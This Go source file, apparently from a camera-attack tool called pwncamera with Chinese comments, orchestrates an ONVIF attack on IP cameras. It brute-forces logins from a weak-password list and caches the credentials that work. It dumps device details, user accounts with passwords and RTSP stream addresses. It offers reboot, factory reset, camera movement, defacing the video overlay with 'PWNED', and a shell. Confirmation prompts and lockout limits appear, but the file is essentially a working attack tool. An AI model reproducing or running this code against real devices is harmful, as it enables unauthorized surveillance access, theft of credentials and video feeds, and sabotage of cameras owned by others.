// onvif_engine.go 编排 ONVIF 链路：端口/凭据组合 → 认证 → 枚举 →
// 可选动作（重启/恢复出厂/PTZ/deface/shell）。
//
// 认证成功后立刻把结果写进缓存，即便后续枚举失败也不丢凭据：
// 对使用者来说「这台设备的口令是 admin/admin」本身就是最有价值的产出。
package functions

import (
	"context"
	"fmt"
	"strings"
	"time"

	"github.com/ctkqiang/pwncamera/internal/constants"
	"github.com/ctkqiang/pwncamera/internal/model"
	"github.com/ctkqiang/pwncamera/internal/network/onvif"
	"github.com/ctkqiang/pwncamera/internal/storage"
	"github.com/ctkqiang/pwncamera/internal/utilities"
)

// OnvifScanResult 汇总一次 ONVIF 探测的产出。
type OnvifScanResult struct {
	Session      *onvif.DetectResult
	Manufacturer string
	DeviceInfo   *model.DeviceInformation
	Users        []model.OnvifUser
	Streams      []string
	// PostActionDone 表示「只做动作」模式下动作是否成功执行。
	PostActionDone bool
}

// ResolveOnvifPorts 决定要探测的端口集合。
func ResolveOnvifPorts(options *model.ScanOptions, kb model.OnvifKnowledgeBase) []int {
	if options.OnvifPort > 0 {
		return []int{options.OnvifPort}
	}

	return kb.Ports
}

// ResolveOnvifCredentials 决定要尝试的用户名/口令集合。
//
// 三个来源按优先级合并：用户显式给出 > 知识库通用弱口令。
// 用户只给用户名时，口令仍走通用表（反之亦然），这正是
// 「已知账号、不知道口令」这类现场最常见的情况。
func ResolveOnvifCredentials(options *model.ScanOptions, kb model.OnvifKnowledgeBase) ([]string, []string) {
	var usernames []string
	var passwords []string

	switch {
	case options.OnvifUsername != "" && options.OnvifPassword != "":
		usernames = ResolveCredentialValues(options.OnvifUsername)
		passwords = ResolveCredentialValues(options.OnvifPassword)

	case options.OnvifUsername != "":
		usernames = ResolveCredentialValues(options.OnvifUsername)
		passwords = kb.Passwords

	case options.OnvifPassword != "":
		usernames = kb.Usernames
		passwords = ResolveCredentialValues(options.OnvifPassword)

	default:
		usernames = kb.Usernames
		passwords = kb.Passwords
	}

	return uniqueStrings(usernames), uniqueStrings(passwords)
}

// AuthenticateOnvif 只做「找端口 + 认证」这一步（含缓存复用与落盘）。
//
// 与枚举拆开的原因：scan 需要把「认证」和「枚举」作为两个独立步骤
// 汇报耗时与结果；子命令（onvif info 等）也只关心能不能连上。
func AuthenticateOnvif(ctx context.Context, options *model.ScanOptions, kb model.OnvifKnowledgeBase, document *model.CacheDocument) *onvif.DetectResult {
	ports := ResolveOnvifPorts(options, kb)
	usernames, passwords := ResolveOnvifCredentials(options, kb)

	// 缓存命中优先：一对已验证过的凭据能省掉整张口令表的远程尝试，
	// 也减少设备侧日志噪声。
	if cached := storage.CachedOnvifAuth(document); cached != nil && options.OnvifUsername == "" && options.OnvifPassword == "" {
		utilities.Info("复用缓存凭据（端口 %d）", cached.Port)

		client, err := onvif.Authenticate(ctx, cached.Host, cached.Port, cached.Username, cached.Password, onvifAttemptTimeout())
		if err == nil {
			utilities.Note("缓存凭据仍然有效（端口 %d）", cached.Port)

			return &onvif.DetectResult{
				Client:          client,
				Port:            cached.Port,
				Username:        cached.Username,
				Password:        cached.Password,
				ResponsivePorts: []int{cached.Port},
			}
		}

		utilities.Warn("缓存凭据已失效，回退到完整字典")
	}

	detectOptions := onvif.DetectOptions{
		Ports:            ports,
		Usernames:        usernames,
		Passwords:        passwords,
		Threads:          defaultThreads(options.Threads),
		Timeout:          onvifAttemptTimeout(),
		RateLimit:        options.RateLimit,
		LockoutThreshold: options.LockoutThreshold,

		OnPortCheck: func(port int) {
			utilities.UpdateProgress(0, len(ports), fmt.Sprintf("探测 ONVIF 端口 %d", port))
		},

		OnAttempt: func(port int, username string, password string) {
			utilities.Debug("尝试 ONVIF %s@%s:%d", username, options.Target, port)
		},

		OnProgress: func(completed int, total int) {
			utilities.UpdateProgress(completed, total, "尝试 ONVIF 凭据组合")
		},

		OnLockout: func(reason string) {
			utilities.Warn("ONVIF 保护熔断：%s", reason)
		},
	}

	utilities.StartProgress("探测 ONVIF 服务...")
	utilities.SetProgressStart()

	session := onvif.Detect(ctx, options.Target, detectOptions)

	utilities.StopProgress()

	if session == nil || session.Client == nil {
		if session != nil && len(session.ResponsivePorts) > 0 {
			utilities.Warn("端口有 ONVIF 响应，但没有凭据通过认证（%d 个响应端口）", len(session.ResponsivePorts))
		}

		return nil
	}

	utilities.Note("认证成功：%s@%s:%d", session.Username, options.Target, session.Port)

	if !options.NoCache {
		storage.UpsertOnvifSuccess(options.Target, model.OnvifAuth{
			Host:     options.Target,
			Port:     session.Port,
			Username: session.Username,
			Password: session.Password,
		}, "", nil)

		utilities.Note("凭据已写入缓存：%s", storage.CachePath(options.Target))
	}

	return session
}

// EnumerateOnvif 在已认证会话上做枚举，并按需执行 ONVIF 动作。
func EnumerateOnvif(ctx context.Context, options *model.ScanOptions, session *onvif.DetectResult, document *model.CacheDocument) OnvifScanResult {
	result := OnvifScanResult{Session: session}

	return finishOnvifSession(ctx, options, result, document)
}

// finishOnvifSession 在认证成功后做枚举与动作，并把厂商/流写回缓存。
func finishOnvifSession(ctx context.Context, options *model.ScanOptions, result OnvifScanResult, document *model.CacheDocument) OnvifScanResult {
	client := result.Session.Client

	utilities.Heading("设备信息", "")

	if information, err := client.DeviceInformation(ctx); err == nil {
		utilities.Block([]utilities.KeyValue{
			{Key: "厂商", Value: information.Manufacturer},
			{Key: "型号", Value: information.Model},
			{Key: "固件", Value: information.Firmware},
			{Key: "序列号", Value: information.Serial},
			{Key: "硬件版本", Value: information.HardwareId},
		}, 3)

		result.DeviceInfo = information
		result.Manufacturer = information.Manufacturer
	} else {
		utilities.Warn("读取设备信息失败: %v", err)
	}

	if users, err := client.Users(ctx); err == nil && len(users) > 0 {
		result.Users = users
		utilities.Heading("账号", fmt.Sprintf("%d 个", len(users)))

		for _, user := range users {
			utilities.Block([]utilities.KeyValue{
				{Key: "用户名", Value: user.Username},
				{Key: "口令", Value: user.Password},
				{Key: "权限", Value: user.Level},
			}, 3)
		}
	}

	settings := client.NetworkSettings(ctx)
	if settings.Hostname != "" || settings.Gateway != "" || settings.DNS != "" || settings.NTP != "" || settings.Protocols != "" {
		utilities.Heading("网络", "")
		utilities.Block([]utilities.KeyValue{
			{Key: "主机名", Value: settings.Hostname},
			{Key: "网关", Value: settings.Gateway},
			{Key: "DNS", Value: settings.DNS},
			{Key: "NTP", Value: settings.NTP},
			{Key: "协议端口", Value: settings.Protocols},
		}, 3)
	}

	if interfaces := client.NetworkInterfaces(ctx); len(interfaces) > 0 {
		utilities.Heading("网卡", fmt.Sprintf("%d 块", len(interfaces)))

		for _, entry := range interfaces {
			pairs := []utilities.KeyValue{
				{Key: "网卡", Value: entry.Name},
				{Key: "类型", Value: entry.Type},
				{Key: "MAC", Value: entry.MAC},
				{Key: "IPv4", Value: entry.IPv4},
			}
			if oui, ok := storage.LookupOUI(entry.MAC); ok {
				pairs = append(pairs, utilities.KeyValue{Key: "OUI 厂商", Value: oui.Display})
				if result.Manufacturer == "" {
					result.Manufacturer = oui.Vendor
					utilities.Note("通过 MAC-OUI 推断设备 OEM 厂商：%s", oui.Display)
				}
			}
			utilities.Block(pairs, 3)
		}
	}

	if profiles, err := client.Profiles(ctx); err == nil && len(profiles) > 0 {
		utilities.Heading("媒体配置档", fmt.Sprintf("%d 个", len(profiles)))

		for _, profile := range profiles {
			utilities.Block([]utilities.KeyValue{
				{Key: "Token", Value: profile.Token},
				{Key: "名称", Value: profile.Name},
				{Key: "编码", Value: profile.Encoding},
				{Key: "分辨率", Value: profile.Resolution},
			}, 3)
		}
	}

	streams := client.StreamURIs(ctx)
	if len(streams) > 0 {
		utilities.Heading("RTSP 流地址", fmt.Sprintf("%d 条", len(streams)))

		for _, stream := range streams {
			utilities.Block([]utilities.KeyValue{{Key: "URL", Value: stream}}, 3)
		}

		result.Streams = streams
	}

	if snapshots := client.SnapshotURIs(ctx); len(snapshots) > 0 {
		utilities.Heading("快照地址", fmt.Sprintf("%d 条", len(snapshots)))

		for _, snapshot := range snapshots {
			utilities.Block([]utilities.KeyValue{
				{Key: "配置档", Value: snapshot.Profile},
				{Key: "URI", Value: snapshot.URI},
			}, 3)
		}
	}

	if !options.NoCache && (result.Manufacturer != "" || len(result.Streams) > 0) {
		storage.UpsertOnvifSuccess(options.Target, model.OnvifAuth{
			Host:     options.Target,
			Port:     result.Session.Port,
			Username: result.Session.Username,
			Password: result.Session.Password,
		}, result.Manufacturer, result.Streams)
	}

	// 动作模式下，枚举结束就执行用户指定的动作并提前返回。
	if options.HasOnvifAction() {
		result.PostActionDone = RunOnvifActions(ctx, options, client)
	}

	return result
}

// RunOnvifActions 执行用户指定的 ONVIF 动作，返回是否成功。
//
// 动作之间互斥（在 ValidateActions 里已校验），这里按顺序判断即可；
// 每个动作执行前都要求确认或显式开关，避免误操作把设备打掉。
func RunOnvifActions(ctx context.Context, options *model.ScanOptions, client *onvif.Client) bool {
	switch {
	case options.Reboot:
		utilities.Warn("即将通过 ONVIF 重启目标摄像头，设备会短暂离线")

		confirmed, err := utilities.Confirm("确认重启?", false)
		if err != nil || !confirmed {
			utilities.Info("已取消重启")
			return false
		}

		if err := client.SystemReboot(ctx); err != nil {
			utilities.Error("重启请求失败: %v", err)
			return false
		}

		utilities.Success("重启请求已被设备受理")
		return true

	case options.Reset:
		utilities.Warn("即将恢复出厂设置：网络配置与账号可能一并丢失")

		confirmed, err := utilities.Confirm("确认恢复出厂设置?", false)
		if err != nil || !confirmed {
			utilities.Info("已取消恢复出厂")
			return false
		}

		if err := client.FactoryReset(ctx, "Hard"); err != nil {
			utilities.Error("恢复出厂请求失败: %v", err)
			return false
		}

		utilities.Success("恢复出厂请求已被设备受理")
		return true

	case options.Deface != "":
		return RunDeface(ctx, options, client)

	case options.Undeface:
		return RunUndeface(ctx, options, client)

	case options.Shell:
		return RunOnvifShell(ctx, options, client)

	case len(options.Move) > 0:
		return RunPtzMoves(ctx, options, client)
	}

	return true
}

// RunPtzMoves 依次执行 PTZ 移动指令。
func RunPtzMoves(ctx context.Context, options *model.ScanOptions, client *onvif.Client) bool {
	tokens := client.PtzProfiles(ctx)
	if len(tokens) == 0 {
		utilities.Error("目标未暴露 PTZ 配置，无法移动")
		return false
	}

	token := tokens[0]

	for _, move := range options.Move {
		pan, tilt := PtzVelocity(move.Direction)
		duration := time.Duration(move.Duration * float64(time.Second))

		utilities.Info("移动摄像头: %s %.1fs", move.Direction, move.Duration)

		if err := client.ContinuousMove(ctx, token, pan, tilt, duration); err != nil {
			utilities.Error("PTZ 移动失败: %v", err)
			return false
		}

		utilities.Success("移动完成: %s", move.Direction)
	}

	return true
}

// RunDeface 用 OSD 文字覆盖画面，并把还原档案写盘。
func RunDeface(ctx context.Context, options *model.ScanOptions, client *onvif.Client) bool {
	message := options.Deface
	if strings.TrimSpace(message) == "" {
		message = "PWNED"
	}

	profile, err := client.BuildDefaceProfile(ctx, options.Target, message)
	if err != nil {
		utilities.Error("读取 OSD 配置失败: %v", err)
		return false
	}

	// 先存档再改写：顺序反了就没有可还原的原始文本。
	if err := SaveDefaceProfile(profile); err != nil {
		utilities.Warn("保存还原档案失败（--undeface 将不可用）: %v", err)
	}

	if err := client.SetOSDText(ctx, profile.OSD, message); err != nil {
		utilities.Error("写入 OSD 失败: %v", err)
		return false
	}

	utilities.Success("已通过 OSD 覆盖画面文字: %s", message)
	utilities.Info2("还原档案: %s", storage.DefaceProfilePath(options.Target))

	return true
}

// RunUndeface 从档案恢复 OSD 文本。
func RunUndeface(ctx context.Context, options *model.ScanOptions, client *onvif.Client) bool {
	profile, err := LoadDefaceProfile(options.Target)
	if err != nil {
		utilities.Error("没有可用的还原档案: %v", err)
		return false
	}

	if err := client.RestoreOSDText(ctx, profile.OSD); err != nil {
		utilities.Error("还原 OSD 失败: %v", err)
		return false
	}

	utilities.Success("已还原 OSD 文本: %s", profile.OSD.PlainText)
	return true
}

// onvifAttemptTimeout 返回单次认证尝试的超时。
func onvifAttemptTimeout() time.Duration {
	return time.Duration(constants.ONVIF_ATTEMPT_TIMEOUT * float64(time.Second))
}
